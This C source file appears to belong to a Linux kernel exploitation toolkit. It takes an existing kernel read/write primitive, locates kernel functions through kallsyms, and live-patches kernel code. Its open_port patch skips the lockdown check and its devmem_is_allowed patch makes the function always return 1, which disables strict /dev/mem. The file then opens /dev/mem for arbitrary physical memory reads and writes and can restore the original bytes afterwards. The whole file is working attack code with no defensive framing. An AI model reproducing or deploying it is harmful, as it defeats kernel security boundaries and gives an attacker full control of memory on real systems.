// SPDX-License-Identifier: GPL-2.0-only
/* /dev/mem as a kernel read/write primitive. See rw_devmem.h. */

#ifndef _GNU_SOURCE
#define _GNU_SOURCE
#endif

#include "rw_devmem.h"
#include "lmm_symbols.h"

#include <errno.h>
#include <fcntl.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

/* mov $1,%eax ; ret. Replaces a whole function body, so the patch does not
 * depend on what the body used to be. */
static const unsigned char return_one[] = {0xb8, 0x01, 0x00, 0x00, 0x00, 0xc3};
/* xor %eax,%eax then nops, standing in for a five byte call. */
static const unsigned char force_zero[] = {0x31, 0xc0, 0x90, 0x90, 0x90};

struct patched_word {
    uint64_t address;
    unsigned char original[sizeof(return_one) > sizeof(force_zero) ? sizeof(return_one)
                                                                   : sizeof(force_zero)];
    size_t length;
    bool taken;
};

struct lmm_devmem {
    int descriptor;
    /* A copy, not a pointer. The caller's struct lmm_rw is frequently a local
     * that has already gone out of scope by the time the patches are put
     * back, and the ops and state inside it outlive that: the operations are
     * static and the state belongs to the backend. */
    struct lmm_rw bootstrap;
    bool have_bootstrap;
    struct patched_word lockdown;
    struct patched_word strict_devmem;
};

/* Find a five byte call to a known function inside a region of code. The
 * displacement is computed from the addresses kallsyms gave rather than
 * assumed, so nothing about the caller's layout is hardcoded. */
static int find_call(struct lmm_rw *rw, uint64_t code, uint64_t size,
                     uint64_t target, size_t *offset)
{
    unsigned char *window;
    int result = -ENOENT;

    window = calloc(1, size);
    if (!window) return -ENOMEM;
    if (lmm_rw_read(rw, code, window, size)) {
        result = -EIO;
        goto out;
    }
    for (size_t index = 0; index + 5 <= size; index++) {
        int32_t displacement;
        uint64_t computed;

        if (window[index] != 0xe8) continue;
        memcpy(&displacement, window + index + 1, sizeof displacement);
        /* The displacement is signed and the callee may sit below the call
         * site, so widen it arithmetically rather than as an unsigned value:
         * casting a negative displacement would place the target above the
         * whole address space. */
        computed = (int64_t)(code + index + 5) + displacement;
        if (computed == target) {
            *offset = index;
            result = 0;
            break;
        }
    }
out:
    free(window);
    return result;
}

static int patch_word(struct lmm_rw *rw, struct patched_word *patched,
                      uint64_t address, const unsigned char *replacement,
                      size_t length)
{
    unsigned char current[8];
    int result;

    if (!rw || !patched || !address || !replacement || !length) return -EINVAL;

    /* Already applied? Replacing a call with a fixed sequence changes the
     * displacement of any later call in the same function, so a second run
     * would otherwise look for a call that has moved and patch the wrong
     * place. Recognising the replacement makes the patch idempotent. */
    result = lmm_rw_read(rw, address, current, length);
    if (result) return result;
    if (!memcmp(current, replacement, length)) {
        memcpy(patched->original, replacement, length);
        patched->address = address;
        patched->length = length;
        patched->taken = true;
        return 0;
    }

    /* The bytes being replaced are what a later restore has to write back, so
     * they are kept in their own buffer: reading the result back into the same
     * place would leave the replacement recorded as the original, and putting
     * the kernel back would then mean writing the patch again. */
    unsigned char verify[8];

    result = lmm_rw_read(rw, address, patched->original, length);
    if (result) return result;
    result = lmm_rw_write(rw, address, replacement, length);
    if (result) return result;

    memset(verify, 0, sizeof verify);
    result = lmm_rw_read(rw, address, verify, length);
    if (result) return result;
    if (memcmp(verify, replacement, length)) return -EIO;

    patched->address = address;
    patched->length = length;
    patched->taken = true;
    return 0;
}

/* Let the mem driver open without asking lockdown, by neutralising the single
 * call that asks. */
static int patch_open_port(struct lmm_rw *rw, struct patched_word *patched)
{
    uint64_t open_port = 0;
    uint64_t locked_down = 0;
    size_t offset = 0;
    int result;

    if (lmm_kallsyms_resolve(NULL, "open_port", &open_port) || !open_port) {
        return -ENOENT;
    }
    if (lmm_kallsyms_resolve(NULL, "security_locked_down", &locked_down) || !locked_down) {
        return -ENOENT;
    }

    /* open_port is small; a generous window costs one read. */
    result = find_call(rw, open_port, 256, locked_down, &offset);
    if (result) return result;

    return patch_word(rw, patched, open_port + offset, force_zero, sizeof force_zero);
}

/* Let /dev/mem reach RAM. */
static int patch_devmem_is_allowed(struct lmm_rw *rw, struct patched_word *patched)
{
    uint64_t address = 0;

    if (lmm_kallsyms_resolve(NULL, "devmem_is_allowed", &address) || !address)
        return -ENOENT;
    return patch_word(rw, patched, address, return_one, sizeof return_one);
}

int lmm_devmem_unlock(struct lmm_rw *bootstrap, struct lmm_devmem **out)
{
    struct lmm_devmem *device;
    int descriptor;

    if (!bootstrap || !out) return -EINVAL;
    device = calloc(1, sizeof *device);
    if (!device) return -ENOMEM;
    device->descriptor = -1;

    {
        int probe = patch_open_port(bootstrap, &device->lockdown);

        if (probe) {
            free(device);
            return -ENOENT;
        }
    }
    {
        int probe = patch_devmem_is_allowed(bootstrap, &device->strict_devmem);

        if (probe) {
            lmm_devmem_close(device);
            return -ENOENT;
        }
    }

    /* Deliberately not O_SYNC: that asks PAT for an uncached mapping and the
     * kernel answers with a warning about the cache mode it gave instead. */
    descriptor = open("/dev/mem", O_RDWR | O_CLOEXEC);
    if (descriptor < 0) {
        int saved = errno;

        lmm_devmem_close(device);
        return saved ? -saved : -EIO;
    }
    device->descriptor = descriptor;
    device->bootstrap = *bootstrap;
    device->have_bootstrap = true;
    *out = device;
    return 0;
}

/* One page at a time. The kernel's own loop refuses to cross into a page
 * whose alias is read-only, so a transfer that straddled one could not be
 * reported as partial without losing the rest. */
static int transfer(struct lmm_devmem *device, uint64_t physical, void *buffer,
                    size_t size, bool writing)
{
    size_t done = 0;

    while (done < size) {
        size_t chunk = size - done;
        size_t to_page = 4096 - (physical & 4095);
        ssize_t count;

        if (chunk > to_page) chunk = to_page;
        if (writing)
            count = pwrite(device->descriptor, (char *)buffer + done, chunk,
                           (off_t)(physical + done));
        else
            count = pread(device->descriptor, (char *)buffer + done, chunk,
                          (off_t)(physical + done));
        if (count < 0) return -errno;
        if ((size_t)count != chunk) return -EIO;
        done += (size_t)count;
    }
    return 0;
}

int lmm_devmem_read(struct lmm_devmem *device, uint64_t physical,
                    void *destination, size_t size)
{
    if (!device || device->descriptor < 0 || !destination) return -EINVAL;
    return transfer(device, physical, destination, size, false);
}

int lmm_devmem_write(struct lmm_devmem *device, uint64_t physical,
                     const void *source, size_t size)
{
    if (!device || device->descriptor < 0 || !source) return -EINVAL;
    return transfer(device, physical, (void *)source, size, true);
}

void lmm_devmem_restore(struct lmm_devmem *device)
{
    if (!device || !device->have_bootstrap) return;

    /* Both words go back. The range checks run on every access rather than
     * only at open, so leaving them in place would keep /dev/mem working for
     * anything that opens it afterwards. */
    if (device->strict_devmem.taken)
        lmm_rw_write(&device->bootstrap, device->strict_devmem.address,
                     device->strict_devmem.original, device->strict_devmem.length);
    if (device->lockdown.taken)
        lmm_rw_write(&device->bootstrap, device->lockdown.address,
                     device->lockdown.original, device->lockdown.length);
    device->have_bootstrap = false;
}

void lmm_devmem_release(struct lmm_devmem *device)
{
    if (!device) return;
    if (device->descriptor >= 0) close(device->descriptor);
    free(device);
}

void lmm_devmem_close(struct lmm_devmem *device)
{
    lmm_devmem_restore(device);
    lmm_devmem_release(device);
}
